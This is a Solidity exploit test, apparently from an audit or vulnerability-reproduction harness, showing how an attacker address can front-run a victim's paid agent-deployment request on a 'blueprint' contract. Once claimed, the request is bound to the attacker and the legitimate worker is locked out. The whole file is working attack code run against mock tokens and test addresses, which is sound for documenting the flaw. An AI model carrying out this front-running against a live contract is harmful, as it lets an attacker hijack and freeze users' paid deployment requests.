// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L13_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER = address(0xBAD);
    address constant LEGIT_WORKER = address(0xC0FFEE);
    uint256 constant COST = 1e18;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(VICTIM, COST * 2);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgentRequest(bytes32 pid, string memory proposal) private returns (bytes32 req) {
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(pid, proposal, address(0), "server", address(mockToken));
        req = blueprint.getLatestDeploymentRequestID(VICTIM);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        _setupPayment();

        bytes32 projectA = keccak256("projectA");
        bytes32 requestA = _createAgentRequest(projectA, "proposalA");

        vm.startPrank(LEGIT_WORKER);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectA, requestA)
        );
        vm.stopPrank();
        assertTrue(okBefore, "legit worker could not claim before attack");

        bytes32 projectB = keccak256("projectB");
        bytes32 requestB = _createAgentRequest(projectB, "proposalB");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(projectB, requestB);

        // Hypothesis: attacker tries to entrench the stuck request via config update.
        // This reverts because only the deployment owner can update config, but the
        // request is already permanently bound to the attacker's worker address.
        vm.prank(ATTACKER);
        try blueprint.updateWorkerDeploymentConfig(address(mockToken), projectB, requestB, "malicious-config") {
        } catch {}

        vm.startPrank(LEGIT_WORKER);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectB, requestB)
        );
        vm.stopPrank();

        assertFalse(okAfter, "operation still works");

        (, address worker) = blueprint.requestDeploymentStatus(requestB);
        assertEq(worker, ATTACKER, "request not bound to attacker");
        assertEq(blueprint.getDeploymentProof(requestB), "", "proof unexpectedly submitted");
    }
}
